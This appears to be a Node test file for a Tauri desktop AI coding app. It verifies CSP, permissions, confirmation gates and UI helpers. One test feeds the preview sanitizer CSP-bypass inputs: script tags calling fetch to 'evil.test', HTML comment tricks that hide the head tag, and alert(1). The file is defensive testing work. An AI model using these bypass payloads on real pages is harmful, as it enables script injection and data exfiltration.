import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import test from "node:test";
import path from "node:path";

const uiRoot = process.cwd();

test("index.html makes zero external CDN requests (no Google Fonts)", () => {
  const html = readFileSync(path.join(uiRoot, "index.html"), "utf8");
  assert.doesNotMatch(html, /fonts\.googleapis\.com/i);
  assert.doesNotMatch(html, /fonts\.gstatic\.com/i);
  assert.match(html, /Portfolio Local Orkestra Coder/);
});

test("tauri.conf.json enables restrictive CSP and matches app name", () => {
  const confRaw = readFileSync(
    path.join(uiRoot, "..", "src-tauri", "tauri.conf.json"),
    "utf8"
  );
  const conf = JSON.parse(confRaw);
  assert.equal(conf.productName, "Portfolio Local Orkestra Coder");
  assert.equal(typeof conf.app.security.csp, "string");
  assert.match(conf.app.security.csp, /default-src 'self'/);
  assert.match(conf.app.security.csp, /object-src 'none'/);
});

test("professions catalog contains 10 sectors and 100 unique professions", () => {
  const src = readFileSync(
    path.join(uiRoot, "src", "lib", "professions.ts"),
    "utf8"
  );
  const sectorIds = [...src.matchAll(/id:\s*"([a-z_]+)"/g)].map((m) => m[1]);
  assert.equal(sectorIds.length, 10);
  const blockMatches = [...src.matchAll(/professions:\s*\[([\s\S]*?)\]/g)];
  assert.equal(blockMatches.length, 10);
  const items = blockMatches.flatMap((m) =>
    [...m[1].matchAll(/"([^"]+)"/g)].map((x) => x[1])
  );
  assert.equal(items.length, 100);
  assert.equal(new Set(items).size, 100);
});

test("BrainDrawer injects restrictive preview CSP into sandboxed iframe", () => {
  const helperSrc = readFileSync(
    path.join(uiRoot, "src", "lib", "v4Helpers.ts"),
    "utf8"
  );
  assert.match(helperSrc, /default-src 'none'/);
  assert.match(helperSrc, /base-uri 'none'/);
  assert.match(helperSrc, /form-action 'none'/);

  const src = readFileSync(
    path.join(uiRoot, "src", "components", "BrainDrawer.tsx"),
    "utf8"
  );
  assert.match(src, /injectPreviewSandboxCsp/);
  assert.match(src, /sandbox="allow-scripts"/);
  assert.match(src, /referrerPolicy="no-referrer"/);
});

test("Build Check requires explicit UI confirmation and Rust IPC confirmed flag", () => {
  const drawerSrc = readFileSync(
    path.join(uiRoot, "src", "components", "BrainDrawer.tsx"),
    "utf8"
  );
  assert.match(drawerSrc, /role="alertdialog"/);
  assert.match(drawerSrc, /confirmVerifyOpen/);
  assert.match(drawerSrc, /onVerifyWorkspace\(true\)/);

  const rustSrc = readFileSync(
    path.join(uiRoot, "..", "src-tauri", "src", "lib.rs"),
    "utf8"
  );
  assert.match(rustSrc, /async fn cmd_verify_workspace\([\s\S]*confirmed:\s*bool/);
  assert.match(rustSrc, /if !confirmed \{/);
});

test("capabilities grant only minimal core:default, allow-start-dragging, and dialog:allow-open permissions", () => {
  const capRaw = readFileSync(
    path.join(uiRoot, "..", "src-tauri", "capabilities", "default.json"),
    "utf8"
  );
  const cap = JSON.parse(capRaw);
  assert.deepEqual(cap.permissions, [
    "core:default",
    "core:window:allow-start-dragging",
    "dialog:allow-open",
  ]);
});

test("Rust IPC requires confirmed flag on manual MCP tool execution", () => {
  const rustSrc = readFileSync(
    path.join(uiRoot, "..", "src-tauri", "src", "lib.rs"),
    "utf8"
  );
  assert.match(rustSrc, /async fn cmd_call_mcp_tool\([\s\S]*confirmed:\s*bool/);
});

test("ModelPickerPopover surfaces local vs external CLI tags, RAM warning and CLI side-effect notice", () => {
  const src = readFileSync(
    path.join(uiRoot, "src", "components", "ModelPickerPopover.tsx"),
    "utf8"
  );
  assert.match(src, /\[LOCAL\]|\[YEREL\]/);
  assert.match(src, /\[EXTERNAL CLI\]|\[HARİCİ\/CLI\]/);
  assert.match(src, /memoryGb\s*<\s*24/);
  assert.match(src, /workspace_autonomous/);
});

test("BrainDrawer and McpAppsPanel enforce mid-run MCP approval and unified diff preview", () => {
  const drawerSrc = readFileSync(
    path.join(uiRoot, "src", "components", "BrainDrawer.tsx"),
    "utf8"
  );
  assert.match(drawerSrc, /onResolveMcpApproval/);
  assert.match(drawerSrc, /unifiedDiff/);
  assert.match(drawerSrc, /onApplyBatch/);
  assert.match(drawerSrc, /onUndoBatch/);

  const mcpSrc = readFileSync(
    path.join(uiRoot, "src", "components", "McpAppsPanel.tsx"),
    "utf8"
  );
  assert.match(mcpSrc, /onOpenDesktopApp/);
  assert.match(mcpSrc, /autoApprovedTools/);
  assert.match(mcpSrc, /role="alertdialog"/);
});

test("injectPreviewSandboxCsp behavioral tests: blocks <header>, bogus comment --!>, and unclosed comment CSP bypasses", async () => {
  const { injectPreviewSandboxCsp, PREVIEW_CSP_POLICY } = await import(
    "../src/lib/v4Helpers.ts"
  );
  assert.match(PREVIEW_CSP_POLICY, /default-src 'none'/);
  assert.match(PREVIEW_CSP_POLICY, /base-uri 'none'/);
  assert.match(PREVIEW_CSP_POLICY, /form-action 'none'/);

  // 1. <header> must NEVER be mistaken for <head>
  const headerOut = injectPreviewSandboxCsp(
    '<header class="top"><h1>Hi</h1></header><script>fetch("https://evil.test")</script>'
  );
  assert.match(
    headerOut,
    /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="[^"]*default-src 'none'[^"]*"><\/head><body><header class="top">/i
  );
  assert.doesNotMatch(headerOut, /<header[^>]*><meta/i);

  // 2. HTML5 bogus comment closer (--!>) containing <head> must NOT trap CSP inside a comment
  const bogusCommentOut = injectPreviewSandboxCsp(
    '<!-- <head> --!><script>fetch("https://evil.test")</script>'
  );
  assert.doesNotMatch(bogusCommentOut, /<!--/);
  assert.match(
    bogusCommentOut,
    /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy"/i
  );

  // 3. Unclosed comment containing <head> must NOT swallow CSP
  const unclosedOut = injectPreviewSandboxCsp(
    "<!--<head><script>alert(1)</script>"
  );
  assert.doesNotMatch(unclosedOut, /<!--/);
  assert.match(
    unclosedOut,
    /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy"/i
  );

  // 4. Normal <head> with attributes preserves attributes and prepends CSP meta
  const normalOut = injectPreviewSandboxCsp(
    '<html><head data-x="1"><title>App</title></head><body>Ok</body></html>'
  );
  assert.match(
    normalOut,
    /<head data-x="1"><meta http-equiv="Content-Security-Policy" content="[^"]*form-action 'none';"><title>App<\/title><\/head>/i
  );

  // 5. Plain HTML snippet wraps cleanly inside <head> + <body>
  const plainOut = injectPreviewSandboxCsp("<div>Hello</div>");
  assert.match(
    plainOut,
    /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy"[^>]+><\/head><body><div>Hello<\/div><\/body><\/html>$/i
  );
});

test("Rust IPC rejects duplicate run_id and masks MCP env secrets over IPC", () => {
  const rustSrc = readFileSync(
    path.join(uiRoot, "..", "src-tauri", "src", "lib.rs"),
    "utf8"
  );
  assert.match(rustSrc, /contains_key\(&run_id\)/);
  assert.match(rustSrc, /"\*\*\*"/);
});

test("Workspace Trust: cmd_discover_system never silently auto-authorizes and v4 IPC commands exist", () => {
  const rustSrc = readFileSync(
    path.join(uiRoot, "..", "src-tauri", "src", "lib.rs"),
    "utf8"
  );
  const discoverBlock = rustSrc.match(
    /async fn cmd_discover_system[\s\S]*?\n\}/
  );
  assert.ok(discoverBlock, "cmd_discover_system must exist");
  assert.doesNotMatch(discoverBlock[0], /authorized_workspace/);
  assert.match(rustSrc, /cmd_get_desktop_dir/);
  assert.match(rustSrc, /cmd_list_recent_workspaces/);
  assert.match(rustSrc, /cmd_get_git_status/);
  assert.match(rustSrc, /cmd_check_project_rules/);

  const appSrc = readFileSync(path.join(uiRoot, "src", "App.tsx"), "utf8");
  assert.doesNotMatch(appSrc, /snap\.workspacePath/);
});

test("WorkspaceHub and bridge support Desktop-default Finder picker and recent workspaces", () => {
  const hubSrc = readFileSync(
    path.join(uiRoot, "src", "components", "WorkspaceHub.tsx"),
    "utf8"
  );
  assert.match(hubSrc, /onPickFolder/);
  assert.match(hubSrc, /recentWorkspaces/);
  assert.match(hubSrc, /onSelectRecent/);
  assert.match(hubSrc, /⌘O/);

  const bridgeSrc = readFileSync(
    path.join(uiRoot, "src", "lib", "bridge.ts"),
    "utf8"
  );
  assert.match(bridgeSrc, /export async function getDesktopDir/);
  assert.match(bridgeSrc, /export async function listRecentWorkspaces/);
  assert.match(bridgeSrc, /export async function getGitStatus/);
  assert.match(bridgeSrc, /export async function checkProjectRules/);
  assert.match(bridgeSrc, /defaultPath/);
});

test("CommandPalette provides keyboard-navigable Cmd+K actions", () => {
  const paletteSrc = readFileSync(
    path.join(uiRoot, "src", "components", "CommandPalette.tsx"),
    "utf8"
  );
  assert.match(paletteSrc, /ArrowDown/);
  assert.match(paletteSrc, /ArrowUp/);
  assert.match(paletteSrc, /Enter/);
  assert.match(paletteSrc, /Escape/);
  assert.match(paletteSrc, /role="dialog"/);
});

test("ModelPickerPopover exposes Ollama num_ctx context window presets", () => {
  const src = readFileSync(
    path.join(uiRoot, "src", "components", "ModelPickerPopover.tsx"),
    "utf8"
  );
  assert.match(src, /contextWindow/);
  assert.match(src, /8192/);
  assert.match(src, /16384/);
  assert.match(src, /32768/);
});

test("BrainDrawer supports Zed-style editable diff review with debounced preview, truncation notice, and neutral diff headers", () => {
  const src = readFileSync(
    path.join(uiRoot, "src", "components", "BrainDrawer.tsx"),
    "utf8"
  );
  assert.match(src, /"edit"/);
  assert.match(src, /editedContents/);
  assert.match(src, /setTimeout\([\s\S]*250/);
  assert.match(src, /startsWith\("\+\+\+ "\)/);
  assert.match(src, /startsWith\("--- "\)/);
  assert.match(src, /diffPreview\?\.truncated/);
});

test("App wires Cmd+K palette, Cmd+O workspace switcher, Git badge, Rules pill, searchable @file, and real tok/s telemetry", () => {
  const appSrc = readFileSync(path.join(uiRoot, "src", "App.tsx"), "utf8");
  assert.match(appSrc, /CommandPalette/);
  assert.match(appSrc, /WorkspaceHub/);
  assert.match(appSrc, /getGitStatus/);
  assert.match(appSrc, /checkProjectRules/);
  assert.match(appSrc, /attachSearch/);
  assert.match(appSrc, /contextWindow/);
  assert.match(appSrc, /tokensPerSec/);
  assert.match(appSrc, /eval_tokens/);
  assert.match(appSrc, /e\.key\.toLowerCase\(\)\s*===\s*"k"/);
  assert.match(appSrc, /e\.key\.toLowerCase\(\)\s*===\s*"o"/);
});

test("Review fix invariants: async cmd_get_git_status, zero silent recents[0] auto-auth, race guard, and empty-workspace guards", () => {
  const rustSrc = readFileSync(
    path.join(uiRoot, "..", "src-tauri", "src", "lib.rs"),
    "utf8"
  );
  assert.match(rustSrc, /async fn cmd_get_git_status/);

  const appSrc = readFileSync(path.join(uiRoot, "src", "App.tsx"), "utf8");
  // Never silently re-authorize recents[0] on boot or Rescan!
  assert.doesNotMatch(appSrc, /setWorkspace\(recents\[0\]\)/);
  // Must guard async workspace switching with a monotonic sequence ref and refresh diff key.
  assert.match(appSrc, /switchSeqRef/);
  assert.match(appSrc, /diffRefreshKey/);

  const drawerSrc = readFileSync(
    path.join(uiRoot, "src", "components", "BrainDrawer.tsx"),
    "utf8"
  );
  // Preview iframe must render edited HTML, Apply All & Build Check must guard !workspacePath.
  assert.match(drawerSrc, /resolvePreviewHtml/);
  assert.match(drawerSrc, /diffRefreshKey/);
  assert.match(drawerSrc, /workspacePath\s*\?\s*void onApplyBatch|!workspacePath/);
});

test("v4Helpers behavioral tests: last-match code-apply, batch edits, null-previewHtml HTML render, Turkish search, and shell-style MCP args", async () => {
  const helpers = await import("../src/lib/v4Helpers.ts");
  const artifacts = [
    {
      id: "art-1",
      title: "index.html",
      language: "html",
      filePath: "index.html",
      content: "<h1>Old</h1>",
      previewHtml: "<h1>Old</h1>",
    },
    {
      id: "art-2",
      title: "app.ts",
      language: "ts",
      filePath: "src/app.ts",
      content: "export const x = 1;",
      previewHtml: null,
    },
    {
      id: "art-3",
      title: "app.ts",
      language: "ts",
      filePath: "src/app.ts",
      content: "export const x = 2;",
      previewHtml: null,
    },
  ];

  // Clicking Apply on a chat code block must resolve back to the LAST matching artifact id (aligning with latest-wins Apply All).
  const matchedHtml = helpers.resolveArtifactForCodeApply(
    artifacts,
    "<h1>Old</h1>",
    "html",
    "index.html",
    () => "synthetic-id"
  );
  assert.equal(matchedHtml.id, "art-1");

  const matchedLatestTs = helpers.resolveArtifactForCodeApply(
    artifacts,
    "export const x = 999;",
    "ts",
    "src/app.ts",
    () => "synthetic-id"
  );
  assert.equal(matchedLatestTs.id, "art-3");

  // Batch items must apply user-edited drafts under matched artifact id (latest wins per path).
  const edits = { "art-1": "<h1>Edited By User</h1>", "art-3": "export const x = 42;" };
  const batch = helpers.buildBatchApplyItems(artifacts, edits);
  assert.deepEqual(batch, [
    { relPath: "index.html", content: "<h1>Edited By User</h1>" },
    { relPath: "src/app.ts", content: "export const x = 42;" },
  ]);

  // HTML preview must render edited content AND fall back to effectiveContent when language is html with null previewHtml.
  assert.equal(
    helpers.resolvePreviewHtml(artifacts[0], edits["art-1"], true),
    "<h1>Edited By User</h1>"
  );
  assert.equal(
    helpers.resolvePreviewHtml(artifacts[1], "export const x = 2;", true),
    null
  );
  assert.equal(
    helpers.resolvePreviewHtml(
      {
        id: "art-null-preview",
        title: "page.html",
        language: "html",
        filePath: "page.html",
        content: "<h1>Direct HTML</h1>",
        previewHtml: null,
      },
      "<h1>Direct HTML</h1>",
      false
    ),
    "<h1>Direct HTML</h1>"
  );

  // Command palette + Turkish İ / ı / I safe search normalization.
  assert.equal(
    helpers.normalizeSearchText("İnsan kaynakları uzmanı").includes("insan"),
    true
  );
  assert.equal(
    helpers.normalizeSearchText("Inspect Active Workspace").includes("inspect"),
    true
  );
  const cmds = [
    { id: "1", group: "Desktop App", label: "Open Workspace in Unity", keywords: "unity" },
    { id: "2", group: "Workspace", label: "Choose Folder from Desktop", keywords: "finder" },
    { id: "3", group: "Klasör", label: "Aktif Klasörü Genel İncele", keywords: "" },
  ];
  assert.equal(helpers.filterPaletteCommands(cmds, "desktop unity").length, 1);
  assert.equal(helpers.filterPaletteCommands(cmds, "desktop unity")[0].id, "1");
  assert.equal(helpers.filterPaletteCommands(cmds, "incele").length, 1);
  assert.equal(helpers.filterPaletteCommands(cmds, "incele")[0].id, "3");
  assert.equal(helpers.filterPaletteCommands(cmds, "İncele").length, 1);

  // Shell-style MCP arg parsing preserves quoted spaces & escaped spaces.
  assert.deepEqual(
    helpers.parseShellStyleArgs('-y @justinpbarnett/unity-mcp --dir "/Users/me/My Game" --tag \'hello world\''),
    ["-y", "@justinpbarnett/unity-mcp", "--dir", "/Users/me/My Game", "--tag", "hello world"]
  );
  assert.deepEqual(
    helpers.parseShellStyleArgs("server.mjs --path /Users/me/My\\ Folder/app --empty \"\""),
    ["server.mjs", "--path", "/Users/me/My Folder/app", "--empty", ""]
  );
  assert.deepEqual(helpers.parseShellStyleArgs("   "), []);
});

test("Deferred minors polish: IME composition guards, modal non-stacking, ARIA listbox, Esc popover, detached HEAD, and diffLoading", () => {
  const paletteSrc = readFileSync(
    path.join(uiRoot, "src", "components", "CommandPalette.tsx"),
    "utf8"
  );
  assert.match(paletteSrc, /isComposing/);
  assert.match(paletteSrc, /role="listbox"/);
  assert.match(paletteSrc, /role="option"/);
  assert.match(paletteSrc, /scrollIntoView/);

  const pickerSrc = readFileSync(
    path.join(uiRoot, "src", "components", "ModelPickerPopover.tsx"),
    "utf8"
  );
  assert.match(pickerSrc, /e\.key === "Escape"/);

  const drawerSrc = readFileSync(
    path.join(uiRoot, "src", "components", "BrainDrawer.tsx"),
    "utf8"
  );
  assert.match(drawerSrc, /diffLoading/);

  const appSrc = readFileSync(path.join(uiRoot, "src", "App.tsx"), "utf8");
  assert.match(appSrc, /isComposing/);
  assert.match(appSrc, /gitStatus\.detached/);
  assert.match(appSrc, /!sidebarOpen/);
  assert.match(appSrc, /msg\.evalTokens\s*\|\|/);
});

test("Composer supports attaching whole @workspace folder, subfolders, and one-click folder inspection", () => {
  const appSrc = readFileSync(path.join(uiRoot, "src", "App.tsx"), "utf8");
  assert.match(appSrc, /"@workspace"/);
  assert.match(appSrc, /attachKind/);
  assert.match(appSrc, /handleInspectWorkspace/);
  assert.match(appSrc, /let disposed = false/);
  assert.match(appSrc, /showToast/);
  assert.match(appSrc, /setVibeSubTab/);
  assert.match(appSrc, /forceRefresh = false/);
});
